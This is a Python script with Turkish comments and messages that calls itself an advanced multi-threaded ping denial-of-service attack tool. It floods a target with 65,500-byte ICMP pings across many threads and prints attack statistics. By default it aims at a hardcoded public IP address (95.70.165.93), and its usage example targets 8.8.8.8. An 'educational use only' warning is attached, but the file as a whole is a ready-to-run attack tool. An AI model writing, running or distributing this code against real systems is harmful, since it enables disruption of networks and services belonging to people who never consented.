#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Gelişmiş Multi-Threaded Ping DoS Saldırı Aracı - Replit Uyumlu
Bu araç sadece eğitim amaçlıdır ve kendi ağınızda test etmek için kullanılmalıdır.
"""

import subprocess
import threading
import time
import sys
import os
import random
import argparse
from concurrent.futures import ThreadPoolExecutor
import signal
import platform

class PingDoS:
    def __init__(self, target_ip, threads=10, duration=60, packet_size=65500):
        self.target_ip = target_ip
        self.threads = threads
        self.duration = duration
        self.packet_size = packet_size
        self.running = True
        self.packet_count = 0
        self.success_count = 0
        self.fail_count = 0
        self.start_time = None
        
    def signal_handler(self, signum, frame):
        """Ctrl+C ile durdurma işleyicisi"""
        print("\n[!] Saldırı durduruluyor...")
        self.running = False
        
    def ping_worker(self, worker_id):
        """Her thread için ping işleyicisi - Replit uyumlu"""
        while self.running and (time.time() - self.start_time) < self.duration:
            try:
                # Platform kontrolü - maksimum paket boyutu
                if platform.system() == "Windows":
                    cmd = ['ping', '-n', '1', '-l', '65500', '-w', '10000', self.target_ip]
                else:
                    # Linux/Replit için ping komutu - maksimum paket boyutu
                    cmd = ['ping', '-c', '1', '-s', '65500', '-W', '10', self.target_ip]
                
                # Ping komutunu çalıştır
                result = subprocess.run(cmd, 
                                      capture_output=True, 
                                      timeout=10,
                                      text=True)
                
                with threading.Lock():
                    self.packet_count += 1
                    
                    if result.returncode == 0:
                        self.success_count += 1
                        print(f"[Thread-{worker_id}] Paket {self.packet_count}: Başarılı")
                    else:
                        self.fail_count += 1
                        print(f"[Thread-{worker_id}] Paket {self.packet_count}: Başarısız")
                        
            except subprocess.TimeoutExpired:
                with threading.Lock():
                    self.fail_count += 1
                    print(f"[Thread-{worker_id}] Paket {self.packet_count}: Timeout")
            except Exception as e:
                with threading.Lock():
                    self.fail_count += 1
                    print(f"[Thread-{worker_id}] Paket {self.packet_count}: Hata - {e}")
            
            # Rastgele bekleme (0.2-1.0 saniye) - büyük paketler için daha uzun bekleme
            time.sleep(random.uniform(0.2, 1.0))
    
    def start_attack(self):
        """Saldırıyı başlat"""
        print("=" * 60)
        print("    GELİŞMİŞ PING DoS SALDIRI ARACI")
        print("=" * 60)
        print(f"[+] Hedef: {self.target_ip}")
        print(f"[+] Thread Sayısı: {self.threads}")
        print(f"[+] Paket Boyutu: {self.packet_size} byte (MAKSIMUM)")
        print(f"[+] Süre: {self.duration} saniye")
        print("=" * 60)
        print("[+] Saldırı başlatılıyor...")
        print("=" * 60)
        
        # Signal handler'ı ayarla
        signal.signal(signal.SIGINT, self.signal_handler)
        
        self.start_time = time.time()
        
        # Thread pool ile saldırıyı başlat
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            
            for i in range(self.threads):
                future = executor.submit(self.ping_worker, i+1)
                futures.append(future)
            
            # İlerleme raporu
            while self.running and (time.time() - self.start_time) < self.duration:
                time.sleep(5)
                elapsed = time.time() - self.start_time
                print(f"\n[İstatistik] Geçen süre: {elapsed:.1f}s | "
                      f"Toplam: {self.packet_count} | "
                      f"Başarılı: {self.success_count} | "
                      f"Başarısız: {self.fail_count}")
            
            # Thread'leri durdur
            self.running = False
            
            # Tüm thread'lerin bitmesini bekle
            for future in futures:
                future.cancel()
        
        self.print_final_stats()
    
    def print_final_stats(self):
        """Final istatistiklerini yazdır"""
        elapsed = time.time() - self.start_time
        print("\n" + "=" * 60)
        print("                    SALDIRI TAMAMLANDI")
        print("=" * 60)
        print(f"Toplam süre: {elapsed:.2f} saniye")
        print(f"Toplam paket: {self.packet_count}")
        print(f"Başarılı paket: {self.success_count}")
        print(f"Başarısız paket: {self.fail_count}")
        if self.packet_count > 0:
            success_rate = (self.success_count / self.packet_count) * 100
            print(f"Başarı oranı: {success_rate:.2f}%")
        print(f"Ortalama paket/saniye: {self.packet_count/elapsed:.2f}")
        print("=" * 60)

def main():
    # Sabit hedef IP adresi
    TARGET_IP = "95.70.165.93"
    
    # Replit için basit argüman işleme
    if len(sys.argv) > 1:
        if sys.argv[1] == "--help" or sys.argv[1] == "-h":
            print("Kullanım: python ping_dos_advanced.py [threads] [duration] [target]")
            print("Örnek: python ping_dos_advanced.py 5 30 8.8.8.8")
            return
        
        threads = int(sys.argv[1]) if len(sys.argv) > 1 else 5
        duration = int(sys.argv[2]) if len(sys.argv) > 2 else 30
        target = sys.argv[3] if len(sys.argv) > 3 else TARGET_IP
    else:
        threads = 5
        duration = 30
        target = TARGET_IP
    
    print("=" * 60)
    print("    PING DoS SALDIRI ARACI - REPLIT UYUMLU")
    print("=" * 60)
    print("UYARI: Bu araç sadece eğitim amaçlıdır!")
    print("Kendi ağınızda test etmek için kullanın.")
    print("Başka kişilerin sistemlerine saldırmak yasaktır!")
    print(f"\n[+] Hedef IP: {target}")
    print(f"[+] Thread Sayısı: {threads}")
    print(f"[+] Süre: {duration} saniye")
    print("=" * 60)
    
    # DoS saldırısını başlat
    dos_attack = PingDoS(target, threads, duration, 65500)  # Maksimum paket boyutu
    dos_attack.start_attack()

if __name__ == "__main__":
    main()
